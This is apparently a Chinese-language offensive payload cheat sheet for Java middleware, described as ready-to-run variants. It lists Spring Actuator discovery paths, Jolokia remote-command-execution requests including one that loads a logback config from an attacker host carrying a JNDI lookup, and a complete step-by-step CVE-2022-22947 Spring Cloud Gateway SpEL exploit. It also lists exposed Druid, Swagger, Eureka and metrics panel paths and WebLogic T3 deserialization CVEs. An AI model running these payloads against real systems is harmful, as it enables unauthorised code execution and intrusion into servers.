# payload 原文 · java-middleware-matrix

> 来源：DJ 原包 java-middleware-matrix.md，代码块原样搬入（11 块 / 58 行）。
> 用法：`payload形态库.md` 讲形态分类；本文件给**可直接跑的具体变体**。不要通读，按需 grep。


## 2.1 探测路径（前缀变体）

```text
/actuator
/actuator/
/manage
/manage/
/management
/management/
/admin
/admin/
/{微服务前缀}/actuator    # /api/actuator / /auth/actuator / /system/actuator
```


## 2.4 jolokia RCE

```text
POST /actuator/jolokia
{"type":"exec","mbean":"java.lang:type=Runtime","operation":"exec","arguments":["id"]}
```

```text
POST /actuator/jolokia
{"type":"exec","mbean":"ch.qos.logback.classic:Name=default,Type=ch.qos.logback.classic.jmx.JMXConfigurator","operation":"reloadByURL","arguments":["http://attacker/logback.xml"]}
# logback.xml 内含 JNDI lookup
```


## 2.5 Spring Cloud Gateway SpEL（CVE-2022-22947）

```bash
# 1. 添加恶意路由
POST /actuator/gateway/routes/evil
{
  "id": "evil",
  "filters": [{
    "name": "AddResponseHeader",
    "args": {
      "name": "Result",
      "value": "#{T(java.lang.Runtime).getRuntime().exec(\"id\")}"
    }
  }],
  "uri": "http://example.com"
}

# 2. 刷新路由
POST /actuator/gateway/refresh

# 3. 触发路由
GET /evil

# 4. 查看响应头 Result（含命令输出）

# 5. 清理
DELETE /actuator/gateway/routes/evil
```


## 3.1 Druid 数据库监控面板

```text
/druid/index.html                  # 默认无密码
/druid/login.html                  # 登录页
/druid/datasource.json             # 数据源信息
/druid/sql.json                    # SQL 执行历史
```


## 3.2 Swagger / OpenAPI

```text
/swagger-ui.html
/swagger-ui/index.html
/v2/api-docs
/v3/api-docs
/swagger-resources
```


## 3.3 Eureka 服务注册中心

```text
/eureka/apps                       # 已注册服务列表（含内网 IP）
/eureka/lastn                      # 最近注册
```


## 3.4 Spring Boot Admin

```text
/instances
/applications
```


## 3.5 Hystrix Dashboard

```text
/hystrix
/hystrix.stream
```


## 3.6 Prometheus / Metrics

```text
/metrics
/prometheus
```


## 4.5 WebLogic T3 反序列化

```text
# T3 协议 7001 端口
# 利用工具：WebLogicScanner / weblogic_t3scan
# 历史漏洞：CVE-2015-4852 / CVE-2017-3248 / CVE-2018-2628 / CVE-2019-2725 / CVE-2020-2883
```
